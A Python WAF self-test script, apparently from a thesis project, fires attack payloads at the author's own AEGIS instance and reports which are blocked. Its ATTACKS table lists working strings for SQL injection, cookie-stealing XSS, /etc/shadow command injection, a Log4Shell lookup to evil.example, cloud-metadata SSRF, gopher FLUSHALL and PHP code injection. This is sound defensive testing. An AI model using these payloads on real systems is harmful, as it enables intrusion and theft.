#!/usr/bin/env python3
"""AEGIS Red-Team Demo: launches a battery of real web attacks against YOUR OWN
running AEGIS instance and shows, live, that the platform blocks them.

Built for the thesis defence: run it in front of the committee and watch every
attack come back 403 (blocked) while benign traffic passes 200.

    python3 scripts/redteam_demo.py                      # target http://127.0.0.1:8080 (your own machine)
    python3 scripts/redteam_demo.py --url http://127.0.0.1:8080 --password '...'
    python3 scripts/redteam_demo.py --fast               # skip the failover load test

AUTHORISATION: only point this at a system YOU own or are explicitly authorised,
in writing, to test. It defaults to localhost (your own AEGIS). Attacking a
third party's systems without written permission is illegal.

Standard library only. A report is written to results/redteam-<time>.md.
"""
from __future__ import annotations

import argparse
import concurrent.futures as cf
import http.cookiejar
import json
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
TTY = sys.stdout.isatty()
G, R, Y, C, B, X = ("\033[32m", "\033[31m", "\033[33m", "\033[36m", "\033[1m", "\033[0m") if TTY else ("",) * 6


def j(b: bytes):
    try:
        return json.loads(b or b"{}")
    except Exception:
        return {}


class Client:
    def __init__(self, base: str, timeout: float = 20):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self.jar = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                              urllib.request.HTTPCookieProcessor(self.jar))

    def req(self, method, path, data=None, cookies=True):
        h = {"accept": "application/json"}
        body = None
        if data is not None:
            body = json.dumps(data).encode()
            h["content-type"] = "application/json"
        r = urllib.request.Request(self.base + path, data=body, method=method, headers=h)
        op = self.op if cookies else urllib.request.build_opener(urllib.request.ProxyHandler({}))
        try:
            with op.open(r, timeout=self.timeout) as resp:
                return resp.status, j(resp.read())
        except urllib.error.HTTPError as e:
            return e.code, j(e.read())
        except Exception as e:
            return 0, {"error": str(e)}

    def get(self, path, cookies=True):
        return self.req("GET", path, cookies=cookies)

    def post(self, path, data, cookies=True):
        return self.req("POST", path, data, cookies=cookies)


# category -> list of (name, query-string payload). Every one of these must be blocked.
ATTACKS = {
    "SQL Injection": [
        ("classic OR 1=1", "?q=' OR 1=1--"),
        ("UNION SELECT", "?id=1 UNION SELECT username,password FROM users"),
        ("boolean blind", "?id=1' AND SLEEP(5)--"),
    ],
    "Cross-Site Scripting": [
        ("script tag", "?q=<script>alert(1)</script>"),
        ("img onerror", "?q=<img src=x onerror=alert(document.cookie)>"),
        ("svg onload", "?q=<svg/onload=alert(1)>"),
    ],
    "Path Traversal": [
        ("etc/passwd", "?f=../../../../etc/passwd"),
        ("windows win.ini", "?f=..\\..\\..\\windows\\win.ini"),
    ],
    "Command Injection": [
        ("cat shadow", "?cmd=;cat /etc/shadow"),
        ("pipe id", "?host=127.0.0.1|id"),
    ],
    "Log4Shell (CVE-2021-44228)": [
        ("jndi ldap", "?x=${jndi:ldap://evil.example/a}"),
        ("nested lookup", "?x=${${lower:j}ndi:dns://evil/a}"),
    ],
    "SSRF (cloud metadata)": [
        ("AWS metadata", "?url=http://169.254.169.254/latest/meta-data/"),
        ("gopher", "?url=gopher://127.0.0.1:6379/_FLUSHALL"),
    ],
    "Template Injection (SSTI)": [
        ("math eval", "?name={{7*7}}"),
        ("python globals", "?name={{self.__class__.__globals__}}"),
    ],
    "Code Injection": [
        ("PHP system", "?c=<?php system('id'); ?>"),
    ],
}

# These are legitimate requests. They must pass (200), proving AEGIS does not just block everything.
BENIGN = [
    ("product search", "?q=wireless+headphones"),
    ("price with braces", "?note=total is ${amount} due"),
    ("normal id", "?id=42"),
]


def banner(url):
    print(f"\n{B}{C}  AEGIS RED-TEAM DEMO{X}  target: {B}{url}{X}")
    print(f"  {Y}Authorised self-test — attacking your own AEGIS instance.{X}\n")


def login(c, password):
    s, d = c.post("/api/auth/login", {"username": "admin", "password": password})
    if s != 200:
        sys.exit(f"{R}login failed ({s}). Pass --password '...' or run where data/ is readable.{X}")
    return d


def pick_app(c):
    s, d = c.get("/api/apps")
    if s != 200 or not d.get("apps"):
        sys.exit(f"{R}no protected apps found ({s}). Is the stack up?{X}")
    return d["apps"][0]


def set_waf(c, app_id, mode):
    c.req("PATCH", f"/api/apps/{app_id}", {"waf_mode": mode})


def my_ip(c):
    s, d = c.get("/api/auth/me")
    return (d or {}).get("client_ip") if s == 200 else None


def agent_response(c, ip, report):
    """Show the SOC agent's automatic reaction to the attack burst."""
    print(f"{B}  Autonomous response (SOC agent):{X}\n")
    s, w = c.get("/api/waf")
    blocks = [b for b in (w or {}).get("blocks", []) if ip and b["cidr"] in (ip, f"{ip}/32", f"{ip}/128")]
    s, inc = c.get("/api/incidents?status=open")
    incs = [i for i in (inc or {}).get("incidents", []) if ip and ip in i.get("title", "")]
    if blocks:
        print(f"    {G}attacker {ip} auto-blocked{X}  reason: {blocks[0].get('reason', 'repeated attacks')}")
    else:
        print(f"    {Y}no auto-block recorded yet{X}")
    print(f"    {G if incs else Y}{len(incs)} incident(s) opened{X}"
          + (f"  — \"{incs[0].get('title', '')}\"" if incs else "") + "\n")
    report.append(f"| Response | auto-block attacker | {ip} | {'blocked' if blocks else 'none'} | "
                  f"{len(incs)} incident(s) |")


def cleanup_self(c, ip):
    """Undo containment of our own demo address so the stack stays reusable (never real attackers)."""
    if not ip:
        return
    s, inc = c.get("/api/incidents?status=open")
    for i in (inc or {}).get("incidents", []):
        if ip in i.get("title", ""):
            c.post(f"/api/incidents/{i['id']}/resolve", {})
    s, w = c.get("/api/waf")
    for b in (w or {}).get("blocks", []):
        if b["cidr"] in (ip, f"{ip}/32", f"{ip}/128"):
            c.req("DELETE", f"/api/waf/blocks/{b['id']}")


def wait_clean_slate(c, app, ip):
    """A legitimate request must pass before we start. If a prior run (<60 s ago) left this
    address inside the agent's attack window, it may be re-contained; clear it and wait it out."""
    base = app["public_path"]
    probe = base + urllib.parse.quote("?id=1", safe="?=&")
    if c.get(probe, cookies=False)[0] == 200:
        return
    print(f"  {Y}recent attack history on this address — waiting for the containment window to clear…{X}")
    for _ in range(22):            # up to ~66 s, the agent's 60 s burst window
        cleanup_self(c, ip)
        time.sleep(3)
        if c.get(probe, cookies=False)[0] == 200:
            print(f"  {G}clean slate ready{X}\n")
            return
    print(f"  {Y}proceeding anyway{X}\n")


def run_attacks(c, base, report):
    total = blocked = 0
    print(f"{B}  Launching attacks (every one should be BLOCKED / 403):{X}\n")
    for cat, items in ATTACKS.items():
        print(f"  {B}{cat}{X}")
        for name, payload in items:
            s, _ = c.get(base + urllib.parse.quote(payload, safe="?=/:&"), cookies=False)
            total += 1
            ok = s == 403
            blocked += ok
            mark = f"{G}BLOCKED 403{X}" if ok else f"{R}LEAKED {s}{X}"
            print(f"    {mark}  {name}")
            report.append(f"| {cat} | {name} | `{payload}` | {s} | {'BLOCKED' if ok else 'LEAKED'} |")
        print()
    return total, blocked


def run_benign(c, base, report):
    print(f"{B}  Legitimate traffic (should PASS / 200 — proves no over-blocking):{X}\n")
    passed = 0
    for name, payload in BENIGN:
        s, _ = c.get(base + urllib.parse.quote(payload, safe="?=&"), cookies=False)
        ok = s == 200
        passed += ok
        mark = f"{G}PASS 200{X}" if ok else f"{Y}got {s}{X}"
        print(f"    {mark}  {name}")
        report.append(f"| Benign | {name} | `{payload}` | {s} | {'PASS' if ok else 'BLOCKED'} |")
    print()
    return len(BENIGN), passed


def failover_test(c, report):
    """Bounded concurrent load through the load balancer while a gateway is down,
    to show the 3-gateway cluster keeps serving. Fixed, small volume — a demo, not a flood."""
    print(f"{B}  Resilience: 60 concurrent requests through the load balancer{X}\n")
    s, d = c.get("/api/cluster")   # authenticated: {healthy, total, leader, serving}
    if s != 200:
        print(f"    {Y}cluster endpoint not available, skipping{X}\n")
        return
    healthy, total, leader = d.get("healthy", "?"), d.get("total", "?"), d.get("leader", "?")
    N = 60

    def one(_):
        st, _ = c.get("/api/cluster/ping", cookies=False)
        return st == 200

    t0 = time.time()
    with cf.ThreadPoolExecutor(max_workers=12) as ex:
        res = list(ex.map(one, range(N)))
    dt = time.time() - t0
    ok = sum(res)
    print(f"    {G if ok==N else Y}{ok}/{N} served{X} in {dt:.1f}s  "
          f"({healthy}/{total} gateways healthy, leader={leader})\n")
    report.append(f"| Resilience | {N} concurrent requests | load balancer | {ok}/{N} 200 | "
                  f"{healthy}/{total} gateways, leader={leader} |")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default=os.environ.get("AEGIS_URL", "http://127.0.0.1:8080"))
    ap.add_argument("--password", default=os.environ.get("AEGIS_PASSWORD"))
    ap.add_argument("--fast", action="store_true", help="skip the failover load test")
    a = ap.parse_args()

    pw = a.password
    if not pw:
        f = ROOT / "data" / "initial_admin_password.txt"
        if f.exists():
            pw = f.read_text().strip()
        else:
            sys.exit("admin password needed: --password '...'  (or run where data/ is readable)")

    banner(a.url)
    c = Client(a.url)
    login(c, pw)
    ip = my_ip(c)
    app = pick_app(c)
    base = app["public_path"]
    prev = app.get("waf_mode", "monitor")
    cleanup_self(c, ip)          # clear any containment left by an earlier run, so this run starts clean
    set_waf(c, app["id"], "block")
    time.sleep(3.0)              # let every gateway refresh its WAF cache (block mode + cleared blocks)
    wait_clean_slate(c, app, ip)  # only waits if a very recent prior run still has us contained

    report = ["# AEGIS Red-Team Demo report", f"", f"- Target: {a.url}",
              f"- Time: {time.strftime('%Y-%m-%d %H:%M:%S')}", "",
              "| Category | Case | Payload | Status | Result |", "|---|---|---|---|---|"]
    try:
        # 1) clean traffic first (before the agent blocks our address), 2) attacks, 3) agent reaction
        btot, bpass = run_benign(c, base, report)
        tot, blk = run_attacks(c, base, report)
        agent_response(c, ip, report)
        if not a.fast:
            failover_test(c, report)
    finally:
        set_waf(c, app["id"], prev)
        cleanup_self(c, ip)

    print(f"{B}  ── SCORECARD ─────────────────────────────{X}")
    print(f"    Attacks blocked : {G if blk==tot else R}{blk}/{tot}{X}")
    print(f"    Benign passed   : {G if bpass==btot else Y}{bpass}/{btot}{X}")
    verdict = (blk == tot and bpass == btot)
    print(f"    Verdict         : {(G+'DEFENCE HOLDS') if verdict else (R+'GAPS FOUND')}{X}\n")

    out = ROOT / "results" / f"redteam-{int(time.time())}.md"
    out.parent.mkdir(exist_ok=True)
    report += ["", f"**Attacks blocked: {blk}/{tot} — Benign passed: {bpass}/{btot}**"]
    out.write_text("\n".join(report))
    print(f"  report: {out}\n")
    sys.exit(0 if verdict else 1)


if __name__ == "__main__":
    main()
